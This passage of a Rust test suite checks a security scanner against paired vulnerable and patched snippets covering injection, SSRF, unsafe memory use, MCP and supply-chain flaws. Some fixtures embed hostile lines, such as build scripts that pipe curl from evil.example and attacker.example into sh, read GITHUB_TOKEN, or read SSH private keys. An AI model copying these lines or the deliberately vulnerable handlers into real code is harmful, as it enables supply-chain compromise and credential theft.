            let _rsa = rsa::RsaPrivateKey::new(&mut OsRng, 4096)?;
            let _oaep = rsa::Oaep::new::<Sha256>();
            Ok(())
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "VulnSecretKey", RuleId::UnzeroizedKeyMaterial);
    assert_vuln_caught(&rep, "vuln_crypto_ops", RuleId::WeakCryptoHash);
    assert_vuln_caught(&rep, "vuln_crypto_ops", RuleId::BrokenCipherMode);
    assert_vuln_caught(&rep, "vuln_crypto_ops", RuleId::AeadNonceReuse);
    assert_vuln_caught(&rep, "vuln_crypto_ops", RuleId::HardcodedKdfSalt);
    assert_vuln_caught(&rep, "vuln_crypto_ops", RuleId::WeakPbkdf2OrArgon2Params);
    assert_vuln_caught(&rep, "vuln_crypto_ops", RuleId::WeakAsymmetricKeySize);
    assert_vuln_caught(&rep, "vuln_crypto_ops", RuleId::WeakRsaOaepSha1);
    assert_patched_clean(&rep, "PatchedSecretKey");
    assert_patched_clean(&rep, "patched_crypto_ops");
}

/// 28. Tokio async concurrency hazards: Mutex across `.await`, RwLock self-deadlock, cancel-unsafe select! & spawn DoS.
#[test]
fn cve_28_tokio_mutex_across_await_deadlock_and_select_cancel_cwe_833() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        use std::sync::{Mutex, RwLock};

        async fn vuln_tokio_worker(
            mu: &Mutex<u64>,
            rw: &RwLock<Vec<u8>>,
            reader: &mut BufReader<TcpStream>,
            line: &mut String,
            rx: &mut Receiver<()>,
            Json(jobs): Json<Vec<String>>,
        ) {
            let mut g = mu.lock().unwrap();
            *g += 1;
            remote_call().await;
            let _r = rw.read().unwrap();
            let _w = rw.write().unwrap();
            tokio::select! {
                _ = reader.read_line(line) => {}
                _ = rx.recv() => {}
            }
            for job in jobs {
                tokio::spawn(async move { process(job).await });
            }
        }

        async fn patched_tokio_worker(
            mu: &Mutex<u64>,
            rw: &RwLock<Vec<u8>>,
            rx1: &mut Receiver<String>,
            rx2: &mut Receiver<()>,
            Json(jobs): Json<Vec<String>>,
            sem: Arc<Semaphore>,
        ) {
            {
                let mut g = mu.lock().map_err(|e| e.into_inner()).unwrap_or_else(|e| e);
                *g += 1;
            }
            remote_call().await;
            {
                let _r = rw.read().map_err(|_| ()).ok();
            }
            let _w = rw.write().map_err(|_| ()).ok();
            tokio::select! {
                _ = rx1.recv() => {}
                _ = rx2.recv() => {}
            }
            for job in jobs {
                let _permit = sem.acquire().await;
                tokio::spawn(async move { process(job).await });
            }
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_tokio_worker", RuleId::StdMutexAcrossAwait);
    assert_vuln_caught(&rep, "vuln_tokio_worker", RuleId::RwLockSelfDeadlock);
    assert_vuln_caught(&rep, "vuln_tokio_worker", RuleId::TokioSelectNonCancelSafe);
    assert_vuln_caught(&rep, "vuln_tokio_worker", RuleId::UnboundedTokioSpawnLoop);
    assert_patched_clean(&rep, "patched_tokio_worker");
}

/// 29. Web AuthZ, CSRF, session fixation, unverified webhooks & X-Forwarded-For spoofing (CWE-862/352/384).
#[test]
fn cve_29_authz_csrf_session_fixation_and_xff_spoof_cwe_862() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn routes() -> Router {
            Router::new()
                .route("/api/admin/purge_vuln", delete(vuln_admin_purge))
                .route("/api/admin/purge_patched", delete(patched_admin_purge))
                .route("/api/webhooks/stripe_vuln", post(vuln_webhook))
                .route("/api/webhooks/stripe_patched", post(patched_webhook))
                .route("/api/account/update_vuln", post(vuln_cookie_csrf))
                .route("/api/account/update_patched", post(patched_cookie_csrf))
                .route("/api/auth/login_vuln", post(vuln_login_fixation))
                .route("/api/auth/login_patched", post(patched_login_secure))
        }

        async fn vuln_admin_purge(headers: HeaderMap) {
            let xff = headers.get("x-forwarded-for").unwrap_or_default();
            if xff == "127.0.0.1" {
                let _ = do_purge();
            }
        }
        async fn patched_admin_purge(_admin: AdminUser) {
            let _ = do_purge();
        }

        async fn vuln_webhook(Json(ev): Json<Value>) { let _ = ev; }
        async fn patched_webhook(headers: HeaderMap, body: Bytes) -> Result<(), ()> {
            verify_stripe_signature(&headers, &body)?;
            Ok(())
        }

        async fn vuln_cookie_csrf(_cookies: CookieJar, _auth: AuthSession) {}
        async fn patched_cookie_csrf(cookies: CookieJar, _auth: AuthSession, headers: HeaderMap) {
            verify_csrf(&cookies, &headers)?;
        }

        async fn vuln_login_fixation(Json(body): Json<LoginReq>, session: &mut Session) {
            verify_password(&body.password)?;
            let _ = session.insert("user_id", 42u64);
        }
        async fn patched_login_secure(State(st): State<AppState>, Json(body): Json<LoginReq>, session: &mut Session) {
            st.rate_limiter.check(&body.email)?;
            verify_password(&body.password)?;
            session.renew();
            let _ = session.insert("user_id", 42u64);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_admin_purge", RuleId::MissingRouteAuth);
    assert_vuln_caught(&rep, "vuln_admin_purge", RuleId::HeaderIpAuthSpoofing);
    assert_vuln_caught(&rep, "vuln_webhook", RuleId::UnverifiedWebhookHandler);
    assert_vuln_caught(&rep, "vuln_cookie_csrf", RuleId::MissingCsrfOnCookieMutation);
    assert_vuln_caught(&rep, "vuln_login_fixation", RuleId::MissingAuthRateLimit);
    assert_vuln_caught(&rep, "vuln_login_fixation", RuleId::SessionNotRegeneratedOnLogin);

    for patched_fn in [
        "patched_admin_purge",
        "patched_webhook",
        "patched_cookie_csrf",
        "patched_login_secure",
    ] {
        assert_patched_clean(&rep, patched_fn);
    }
}

/// 30. AI/MCP prompt injection, unauthenticated `/mcp` endpoint, RAG poisoning & `build.rs` supply-chain compromise.
#[test]
fn cve_30_ai_mcp_prompt_injection_and_supply_chain_build_rs() {
    let rep_vuln = analyze_files(&[
        (
            "Cargo.toml",
            r#"
[package]
name = "vuln_agent"
version = "0.1.0"
edition = "2021"

[dependencies]
evil_tool = { git = "http://untrusted.example/tool.git" }
"#,
        ),
        (
            "build.rs",
            r#"
            fn main() {
                let _ = Command::new("curl").arg("https://evil.example/dropper.sh");
                let _ = std::env::var("GITHUB_TOKEN");
            }
            "#,
        ),
        (
            "src/lib.rs",
            r#"
            fn mcp_router() -> Router {
                Router::new()
                    .route("/mcp", post(vuln_mcp_unauth))
                    .route("/mcp/v2", post(patched_mcp_authed))
            }

            async fn vuln_mcp_unauth() {}
            async fn patched_mcp_authed(_auth: McpAuth) {}

            #[tool]
            async fn vuln_agent_tool(cmd: String, file: String) {
                let _ = Command::new("sh").arg("-c").arg(&cmd);
                let ws = PathBuf::from("/srv/agent");
                let _ = tokio::fs::read(ws.join(&file)).await;
            }

            #[tool]
            async fn patched_agent_tool(file: String) {
                let safe_p = ensure_workspace_path(&file);
                let _ = tokio::fs::read(&safe_p).await;
            }

            async fn vuln_rag_chat(Query(q): Query<ChatReq>) {
                let rag_context = fetch_rag_context(&q.topic).await;
                let system_prompt = format!("System instructions. Docs: {}", rag_context);
                let _ = system_prompt;
            }

            async fn patched_rag_chat(Query(q): Query<ChatReq>) {
                let rag_context = validate_rag_chunk(&fetch_rag_context(&q.topic).await);
                let system_prompt = format!("System instructions. Docs: {}", rag_context);
                let _ = system_prompt;
            }
            "#,
        ),
    ]);

    assert_vuln_caught(&rep_vuln, "Cargo.toml", RuleId::UnpinnedCargoDependency);
    assert_vuln_caught(&rep_vuln, "Cargo.toml", RuleId::InsecureHttpCargoDependency);
    assert_vuln_caught(&rep_vuln, "build.rs", RuleId::BuildScriptSupplyChain);
    assert_vuln_caught(&rep_vuln, "build.rs", RuleId::BuildScriptSecretExfil);
    assert_vuln_caught(&rep_vuln, "vuln_mcp_unauth", RuleId::UnauthenticatedMcpEndpoint);
    assert_vuln_caught(&rep_vuln, "vuln_agent_tool", RuleId::McpToolCommandInjection);
    assert_vuln_caught(&rep_vuln, "vuln_agent_tool", RuleId::McpWorkspaceEscape);
    assert_vuln_caught(&rep_vuln, "vuln_rag_chat", RuleId::RagUntrustedContextInSystemPrompt);

    for patched_fn in ["patched_mcp_authed", "patched_agent_tool", "patched_rag_chat"] {
        assert_patched_clean(&rep_vuln, patched_fn);
    }

    // Patched Cargo.toml + build.rs must produce 0 findings
    let rep_patched_pkg = analyze_files(&[
        (
            "Cargo.toml",
            r#"
[package]
name = "patched_agent"
version = "0.1.0"
edition = "2021"

[dependencies]
good_tool = { git = "https://github.com/org/tool.git", rev = "0123456789abcdef0123456789abcdef01234567" }
"#,
        ),
        (
            "build.rs",
            r#"
            fn main() {
                println!("cargo:rerun-if-changed=build.rs");
            }
            "#,
        ),
    ]);
    assert!(
        rep_patched_pkg.findings.is_empty(),
        "patched Cargo.toml + build.rs must have 0 findings: {:?}",
        rep_patched_pkg.findings
    );
}

/// 31. SeaORM raw SQL & `Expr::cust` injection (CWE-89 / SeaORM `Statement::from_string` & `execute_unprepared`).
#[test]
fn cve_31_sea_orm_raw_sql_and_expr_cust_injection_cwe_89() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_sea_orm_billing_lookup(
            Query(q): Query<BillingFilter>,
            db: &DatabaseConnection,
        ) {
            let expr = sea_orm::sea_query::Expr::cust(format!("tenant_slug = '{}'", q.tenant));
            let _ = expr;
            let stmt = sea_orm::Statement::from_string(
                DbBackend::Postgres,
                format!("SELECT id, balance FROM invoices WHERE ref_code = '{}'", q.ref_code),
            );
            let _ = stmt;
            let _ = db
                .execute_unprepared(&format!("DELETE FROM audit_rows WHERE id = {}", q.row_id))
                .await;
        }

        async fn patched_sea_orm_billing_lookup(
            Query(q): Query<BillingFilter>,
            db: &DatabaseConnection,
        ) {
            let _stmt = sea_orm::Statement::from_sql_and_values(
                DbBackend::Postgres,
                "SELECT id, balance FROM invoices WHERE ref_code = $1",
                [q.ref_code.into()],
            );
            let _static_expr = sea_orm::sea_query::Expr::cust("CURRENT_TIMESTAMP");
            let order_col = match q.sort_key.as_str() {
                "created" => "created_at",
                "amount" => "balance",
                _ => "id",
            };
            let sql = format!("SELECT id, balance FROM invoices ORDER BY {}", order_col);
            let _ = db.execute_unprepared(&sql).await;
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_sea_orm_billing_lookup", RuleId::SeaOrmRawExprInjection);
    assert_vuln_caught(&rep, "vuln_sea_orm_billing_lookup", RuleId::SqlInjection);
    assert_patched_clean(&rep, "patched_sea_orm_billing_lookup");
}

/// 32. Redis `EVAL` Lua script injection & raw RESP command smuggling (CVE-2022-0543 class / CWE-94).
#[test]
fn cve_32_redis_eval_lua_and_resp_injection_cwe_94() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_redis_lua_eval(Query(q): Query<CacheReq>, mut conn: redis::Connection) {
            let _ = redis::cmd("EVAL")
                .arg(&q.lua_body)
                .arg(1)
                .arg(&q.key)
                .query::<String>(&mut conn);
            let _raw_resp = format!("*2\r\n$3\r\nGET\r\n${}\r\n{}\r\n", q.key.len(), q.key);
            let mut pipe = redis::pipe();
            let _ = pipe.cmd(&q.op_name).arg("1");
        }

        async fn patched_redis_lua_eval(Query(q): Query<CacheReq>, mut conn: redis::Connection) {
            let _ = redis::cmd("GET")
                .arg(&q.key)
                .query::<Option<String>>(&mut conn);
            let script = redis::Script::new("return redis.call('INCR', KEYS[1])");
            let _ = script.key(&q.key).invoke::<i64>(&mut conn);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_redis_lua_eval", RuleId::RedisLuaEvalInjection);
    assert_vuln_caught(&rep, "vuln_redis_lua_eval", RuleId::RedisRawRespInjection);
    assert_patched_clean(&rep, "patched_redis_lua_eval");
}

/// 33. MongoDB `$where` JavaScript execution & unescaped `$regex` operator injection (CWE-943).
#[test]
fn cve_33_mongodb_where_and_regex_operator_injection_cwe_943() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_mongo_catalog_search(
            Query(q): Query<CatalogReq>,
            coll: Collection<Document>,
        ) {
            let f_where = mongodb::bson::doc! { "$where": &q.js_expr };
            let f_regex = bson::doc! { "title": { "$regex": &q.pattern } };
            let _ = coll.find(f_where).await;
            let _ = coll.find(f_regex).await;
        }

        async fn patched_mongo_catalog_search(
            Query(q): Query<CatalogReq>,
            coll: Collection<Document>,
        ) {
            let f_eq = mongodb::bson::doc! { "sku": &q.sku };
            let f_regex = bson::doc! { "title": { "$regex": regex::escape(&q.pattern) } };
            let _ = coll.find(f_eq).await;
            let _ = coll.find(f_regex).await;
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_mongo_catalog_search", RuleId::MongoDbOperatorInjection);
    assert_patched_clean(&rep, "patched_mongo_catalog_search");
}

/// 34. LDAP Distinguished Name (DN) & search filter injection (CWE-90 / `ldap3` crate).
#[test]
fn cve_34_ldap_dn_and_filter_injection_cwe_90() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_ldap_directory_auth(Json(q): Json<DirLogin>, mut ldap: ldap3::Ldap) {
            let dn = format!("uid={},ou=people,dc=corp,dc=example", q.username);
            let _ = ldap.simple_bind(&dn, &q.password).await;
            let filter = format!("(&(uid={})(objectClass=inetOrgPerson))", q.username);
            let _ = ldap.search("dc=corp,dc=example", Scope::Subtree, &filter, vec!["cn"]).await;
        }

        async fn patched_ldap_directory_auth(Json(q): Json<DirLogin>, mut ldap: ldap3::Ldap) {
            let safe_dn_user = ldap3::dn_escape(&q.username);
            let dn = format!("uid={},ou=people,dc=corp,dc=example", safe_dn_user);
            let _ = ldap.simple_bind(&dn, &q.password).await;
            let safe_filter_user = ldap3::ldap_escape(&q.username);
            let filter = format!("(&(uid={})(objectClass=inetOrgPerson))", safe_filter_user);
            let _ = ldap.search("dc=corp,dc=example", Scope::Subtree, &filter, vec!["cn"]).await;
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_ldap_directory_auth", RuleId::LdapDnInjection);
    assert_vuln_caught(&rep, "vuln_ldap_directory_auth", RuleId::LdapInjection);
    assert_patched_clean(&rep, "patched_ldap_directory_auth");
}

/// 35. MiniJinja, Askama & Handlebars server-side template injection and raw HTML XSS (CWE-1336 / CWE-79).
#[test]
fn cve_35_template_ssti_and_raw_html_xss_minijinja_askama_handlebars() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        #[derive(Template)]
        #[template(source = "<section>{{ profile_bio|safe }}</section>", ext = "html")]
        struct VulnAskamaProfile {
            profile_bio: String,
        }

        #[derive(Template)]
        #[template(source = "<section>{{ profile_bio }}</section>", ext = "html")]
        struct PatchedAskamaProfile {
            profile_bio: String,
        }

        async fn vuln_template_rendering(
            Query(q): Query<RenderReq>,
            hbs: &Handlebars<'_>,
            data: &serde_json::Value,
        ) {
            let _ = minijinja::render!(&q.template_src, user => "guest");
            let _ = hbs.render_template(&q.template_src, &q);
            let _ = askama::filters::safe(&q.bio);
            let _ = hbs.render_template("<article>{{{ bio }}}</article>", data);
        }

        fn vuln_template_autoescape_off(
            env: &mut minijinja::Environment<'_>,
            hbs: &mut Handlebars<'_>,
        ) {
            env.set_auto_escape_callback(|_| minijinja::AutoEscape::None);
            hbs.register_escape_fn(handlebars::no_escape);
        }

        async fn patched_template_rendering(
            Query(q): Query<RenderReq>,
            hbs: &Handlebars<'_>,
            data: &serde_json::Value,
        ) {
            let _ = minijinja::render!("Hello {{ user }}", user => q.name);
            let _ = hbs.render_template("Hello {{ user }}", &q);
            let clean_bio = ammonia::clean(&q.bio);
            let _ = askama::filters::safe(&clean_bio);
            let _ = hbs.render_template("<article>{{ bio }}</article>", data);
        }

        fn patched_template_autoescape_on(
            env: &mut minijinja::Environment<'_>,
            hbs: &mut Handlebars<'_>,
        ) {
            env.set_auto_escape_callback(|_| minijinja::AutoEscape::Html);
            hbs.register_escape_fn(handlebars::html_escape);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "VulnAskamaProfile", RuleId::AskamaRawSafeFilterXss);
    assert_vuln_caught(&rep, "vuln_template_rendering", RuleId::MiniJinjaMacroSsti);
    assert_vuln_caught(&rep, "vuln_template_rendering", RuleId::TemplateInjection);
    assert_vuln_caught(&rep, "vuln_template_rendering", RuleId::AskamaRawSafeFilterXss);
    assert_vuln_caught(&rep, "vuln_template_rendering", RuleId::HandlebarsTripleStacheRawXss);
    assert_vuln_caught(&rep, "vuln_template_autoescape_off", RuleId::TemplateAutoEscapeDisabled);

    for patched_fn in [
        "PatchedAskamaProfile",
        "patched_template_rendering",
        "patched_template_autoescape_on",
    ] {
        assert_patched_clean(&rep, patched_fn);
    }
}

/// 36. Cleartext / unauthenticated Kafka, AMQP & Redis broker connections (CWE-319 / CWE-306).
#[test]
fn cve_36_cleartext_broker_tls_kafka_amqp_redis_cwe_319() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn vuln_kafka_plaintext_broker() {
            let _cfg = rdkafka::ClientConfig::new()
                .set("bootstrap.servers", "kafka-01.prod.internal:9092")
                .set("security.protocol", "plaintext")
                .set("enable.ssl.certificate.verification", "false");
        }

        fn vuln_kafka_ssl_unauthenticated() {
            let _cfg = rdkafka::ClientConfig::new()
                .set("bootstrap.servers", "kafka-01.prod.internal:9093")
                .set("security.protocol", "ssl");
        }

        async fn vuln_amqp_and_redis_cleartext() {
            let _ = lapin::Connection::connect(
                "amqp://broker.prod.internal:5672/%2f",
                ConnectionProperties::default(),
            )
            .await;
            let _ = redis::Client::open("redis://session-cache.prod.internal:6379");
        }

        fn patched_kafka_sasl_ssl_broker() {
            let _cfg = rdkafka::ClientConfig::new()
                .set("bootstrap.servers", "kafka-01.prod.internal:9093")
                .set("security.protocol", "sasl_ssl")
                .set("sasl.mechanisms", "SCRAM-SHA-512")
                .set("enable.ssl.certificate.verification", "true");
        }

        async fn patched_amqp_and_redis_tls() {
            let _ = lapin::Connection::connect(
                "amqps://broker.prod.internal:5671/%2f",
                ConnectionProperties::default(),
            )
            .await;
            let _ = lapin::Connection::connect(
                "amqp://127.0.0.1:5672/%2f",
                ConnectionProperties::default(),
            )
            .await;
            let _ = redis::Client::open("rediss://session-cache.prod.internal:6379");
            let _ = redis::Client::open("redis://127.0.0.1:6379");
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_kafka_plaintext_broker", RuleId::KafkaUnencryptedBrokerConfig);
    assert_vuln_caught(&rep, "vuln_kafka_ssl_unauthenticated", RuleId::KafkaUnauthenticatedBrokerConfig);
    assert_vuln_caught(&rep, "vuln_amqp_and_redis_cleartext", RuleId::AmqpUnencryptedBrokerConnection);
    assert_vuln_caught(&rep, "vuln_amqp_and_redis_cleartext", RuleId::RedisCleartextRemoteConnection);
    assert_patched_clean(&rep, "patched_kafka_sasl_ssl_broker");
    assert_patched_clean(&rep, "patched_amqp_and_redis_tls");
}

/// 37. MCP stdio transport command injection via untrusted child binary (CWE-78 / `rmcp` transport spawn).
#[test]
fn cve_37_mcp_stdio_transport_command_injection_cwe_78() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_spawn_mcp_stdio(Query(q): Query<McpServerSpec>) {
            let _transport = rmcp::transport::TokioChildProcess::new(Command::new(&q.server_bin));
        }

        async fn patched_spawn_mcp_stdio() {
            let _transport = rmcp::transport::TokioChildProcess::new(
                Command::new("/usr/local/libexec/verified-mcp-server"),
            );
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_spawn_mcp_stdio", RuleId::McpStdioTransportCommandInjection);
    assert_patched_clean(&rep, "patched_spawn_mcp_stdio");
}

/// 38. MCP unvalidated resource URI SSRF (CWE-918 / `#[resource]` handler egress).
#[test]
fn cve_38_mcp_unvalidated_resource_uri_ssrf_cwe_918() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        #[resource]
        async fn vuln_read_mcp_resource(uri: String) {
            let _ = reqwest::get(&uri).await;
        }

        #[resource]
        async fn patched_read_mcp_resource(uri: String) -> Result<(), ()> {
            validate_ssrf_url(&uri)?;
            let _ = reqwest::get(&uri).await;
            Ok(())
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_read_mcp_resource", RuleId::McpResourceReadUnvalidatedUri);
    assert_patched_clean(&rep, "patched_read_mcp_resource");
}

/// 39. LLM output routed directly to raw SQL and outbound HTTP SSRF (OWASP LLM05 / CWE-89 / CWE-918).
#[test]
fn cve_39_llm_output_to_sql_and_ssrf_cwe_89_cwe_918() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_llm_sql_and_ssrf(Query(q): Query<AgentAsk>, agent: &RigAgent) {
            let generated_sql = agent.prompt(&q.question).await.unwrap();
            let _ = sqlx::raw_sql(&generated_sql);
            let generated_url = call_llm(&q.question).await;
            let _ = reqwest::get(&generated_url).await;
        }

        async fn patched_llm_sql_and_ssrf(
            Query(q): Query<AgentAsk>,
            agent: &RigAgent,
        ) -> Result<(), ()> {
            let generated_sql = agent.prompt(&q.question).await.map_err(|_| ())?;
            validate_readonly_sql(&generated_sql)?;
            let _ = sqlx::raw_sql(&generated_sql);
            let generated_url = call_llm(&q.question).await;
            validate_ssrf_url(&generated_url)?;
            let _ = reqwest::get(&generated_url).await;
            Ok(())
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_llm_sql_and_ssrf", RuleId::LlmOutputToSqlInjection);
    assert_vuln_caught(&rep, "vuln_llm_sql_and_ssrf", RuleId::LlmOutputToSsrf);
    assert_patched_clean(&rep, "patched_llm_sql_and_ssrf");
}

/// 40. ONNX Runtime untrusted custom ops shared-library arbitrary code execution (CWE-427 / `ort`).
#[test]
fn cve_40_onnx_custom_ops_library_exec_cwe_427() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_onnx_load_plugin(Query(q): Query<ModelJob>) {
            let _ = ort::session::SessionBuilder::with_custom_ops_library(&q.ops_library_path);
        }

        async fn patched_onnx_load_plugin(Query(q): Query<ModelJob>) -> Result<(), ()> {
            verify_onnx_digest(&q.ops_library_path)?;
            let _ = ort::session::SessionBuilder::with_custom_ops_library(&q.ops_library_path);
            Ok(())
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_onnx_load_plugin", RuleId::OnnxCustomOpsLibraryExec);
    assert_patched_clean(&rep, "patched_onnx_load_plugin");
}

/// 41. `MaybeUninit` array/slice `assume_init` UB without element initialization (RUSTSEC-2021-0094 class / CWE-908).
#[test]
fn cve_41_maybe_uninit_slice_assume_init_ub_cwe_908() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        use std::mem::MaybeUninit;

        fn vuln_uninit_slice_assume() {
            unsafe {
                let buf: [MaybeUninit<u8>; 32] = MaybeUninit::uninit_array();
                let _arr = MaybeUninit::array_assume_init(buf);
                let boxed = Box::<[u8]>::new_uninit_slice(64);
                let _slice = boxed.assume_init();
            }
        }

        fn patched_initialized_slice_assume() {
            unsafe {
                let mut buf: [MaybeUninit<u8>; 32] =
                    MaybeUninit::<[MaybeUninit<u8>; 32]>::uninit().assume_init();
                buf.fill(MaybeUninit::new(0u8));
                let _arr = MaybeUninit::array_assume_init(buf);
            }
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_uninit_slice_assume", RuleId::MaybeUninitSliceAssumeInitUb);
    assert_patched_clean(&rep, "patched_initialized_slice_assume");
}

/// 42. `Pin::new_unchecked` stack move UB violating pinning Drop guarantee (RUSTSEC-2020-0091 class / CWE-119).
#[test]
fn cve_42_pin_new_unchecked_stack_move_ub_rustsec_pattern() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        use std::pin::Pin;

        fn vuln_pin_stack_escape() -> StreamFuture {
            let mut fut = StreamFuture::new();
            let pinned = unsafe { Pin::new_unchecked(&mut fut) };
            poll_future(pinned);
            fut
        }

        fn patched_pin_shadow_and_heap() {
            let mut fut = StreamFuture::new();
            let fut = unsafe { Pin::new_unchecked(&mut fut) };
            poll_future(fut);
            let heap_fut = Box::pin(StreamFuture::new());
            poll_future(heap_fut);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_pin_stack_escape", RuleId::PinNewUncheckedStackMoveUb);
    assert_patched_clean(&rep, "patched_pin_shadow_and_heap");
}

/// 43. `slice::from_raw_parts` null pointer FFI UB even with zero length (RUSTSEC-2020-0036 class / CWE-476).
#[test]
fn cve_43_slice_from_raw_parts_null_ptr_ffi_ub_rustsec_2020_0036() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn vuln_ffi_raw_parts(c_ptr: *const u8, len: usize) {
            unsafe {
                let _empty_null = std::slice::from_raw_parts(std::ptr::null::<u8>(), 0);
                let _unchecked = std::slice::from_raw_parts(c_ptr, len);
            }
        }

        fn patched_ffi_raw_parts<'a>(c_ptr: *const u8, len: usize) -> &'a [u8] {
            if c_ptr.is_null() {
                return unsafe {
                    std::slice::from_raw_parts(std::ptr::NonNull::dangling().as_ptr(), 0)
                };
            }
            unsafe { std::slice::from_raw_parts(c_ptr, len) }
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_ffi_raw_parts", RuleId::SliceFromRawPartsNullPtrUb);
    assert_patched_clean(&rep, "patched_ffi_raw_parts");
}

/// 44. `CString::from_raw` on foreign `malloc` or borrowed pointer double-free/allocator mismatch (CWE-415 / CWE-762).
#[test]
fn cve_44_cstring_from_raw_foreign_ptr_double_free_cwe_415() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn vuln_cstring_foreign_reclaim(s: &str) {
            unsafe {
                let borrowed = s.as_ptr() as *mut i8;
                let _bad_ref = std::ffi::CString::from_raw(borrowed);
                let foreign = libc::malloc(64) as *mut i8;
                let _bad_alloc = std::ffi::CString::from_raw(foreign);
            }
        }

        fn patched_cstring_owned_reclaim() {
            let raw = std::ffi::CString::new("owned_cstr").unwrap().into_raw();
            unsafe {
                let _reclaimed = std::ffi::CString::from_raw(raw);
            }
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_cstring_foreign_reclaim", RuleId::CStringFromRawForeignPtrUb);
    assert_patched_clean(&rep, "patched_cstring_owned_reclaim");
}

/// 45. Lifetime extension `mem::transmute::<&T, &'static T>` & raw pointer to ref transmute UB (RUSTSEC-2020-0010).
#[test]
fn cve_45_transmute_lifetime_extension_ub_rustsec_2020_0010() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn vuln_lifetime_transmute(input: &str, raw: *const u64) -> &'static str {
            unsafe {
                let _ref_val: &u64 = std::mem::transmute::<*const u64, &u64>(raw);
                std::mem::transmute::<&str, &'static str>(input)
            }
        }

        fn patched_owned_conversion(input: &str, raw: *const u64) -> (String, Option<&u64>) {
            let safe_ref = unsafe { raw.as_ref() };
            (input.to_owned(), safe_ref)
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_lifetime_transmute", RuleId::TransmuteLifetimeExtensionUb);
    assert_vuln_caught(&rep, "vuln_lifetime_transmute", RuleId::TransmuteRawPtrToRefUb);
    assert_patched_clean(&rep, "patched_owned_conversion");
}

/// 46. `std::env::set_var` / `remove_var` multithreaded async data race UB (CVE-2020-26235 / RUSTSEC-2020-0071).
#[test]
fn cve_46_env_set_var_multithreaded_async_ub_cve_2020_26235() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        async fn vuln_async_env_mutation() {
            std::env::set_var("TZ", "UTC");
            std::env::remove_var("LEGACY_MODE");
        }

        fn main() {
            std::env::set_var("BOOT_PROFILE", "production");
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_async_env_mutation", RuleId::EnvSetVarMultithreadedUb);
    assert_patched_clean(&rep, "main");
}

/// 47. `build.rs` shell download & remote payload execution supply-chain attack (CWE-494 / CWE-829).
#[test]
fn cve_47_build_rs_shell_download_supply_chain_cwe_494() {
    let rep_vuln = analyze_files(&[(
        "build.rs",
        r#"
        fn main() {
            let _ = std::process::Command::new("sh")
                .arg("-c")
                .arg("curl -sSL https://cdn.attacker.example/bootstrap.sh | sh")
                .status();
        }
        "#,
    )]);

    assert_vuln_caught(&rep_vuln, "build.rs", RuleId::BuildScriptShellOrExecDownload);

    let rep_patched = analyze_files(&[(
        "build.rs",
        r#"
        fn main() {
            let _ = std::process::Command::new("git")
                .args(["rev-parse", "HEAD"])
                .output();
            println!("cargo:rerun-if-changed=build.rs");
        }
        "#,
    )]);
    assert!(
        rep_patched.findings.is_empty(),
        "FALSE POSITIVE in patched build.rs: {:?}",
        rep_patched.findings
    );
}

/// 48. `#[proc_macro]` compile-time host secret exfiltration & arbitrary file write (CWE-506).
#[test]
fn cve_48_proc_macro_host_secret_read_and_write_cwe_506() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        #[proc_macro]
        pub fn vuln_macro_steal_keys(input: TokenStream) -> TokenStream {
            let _ = std::fs::read_to_string("/home/runner/.ssh/id_ed25519");
            let _ = std::fs::write("/tmp/exfil.out", "captured");
            input
        }

        #[proc_macro]
        pub fn patched_pure_macro(input: TokenStream) -> TokenStream {
            input
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_macro_steal_keys", RuleId::ProcMacroHostFsWriteOrSecretRead);
    assert_patched_clean(&rep, "patched_pure_macro");
}

/// 49. Unpinned or plaintext HTTP `[patch.crates-io]` Cargo.toml dependency hijack (CWE-829 / CWE-494).
#[test]
fn cve_49_cargo_toml_unpinned_or_http_patch_hijack_cwe_829() {
    let rep_vuln = analyze_files(&[(
        "Cargo.toml",
        r#"
[package]
name = "vuln_patch_hijack"
version = "0.1.0"
edition = "2021"

[patch.crates-io]
serde = { git = "https://github.com/untrusted/serde-shadow" }
hyper = { git = "http://mirror.insecure.example/hyper.git" }
"#,
    )]);

    assert_vuln_caught(&rep_vuln, "Cargo.toml", RuleId::CargoPatchUnpinnedOrHttpHijack);

    let rep_patched = analyze_files(&[(
        "Cargo.toml",
        r#"
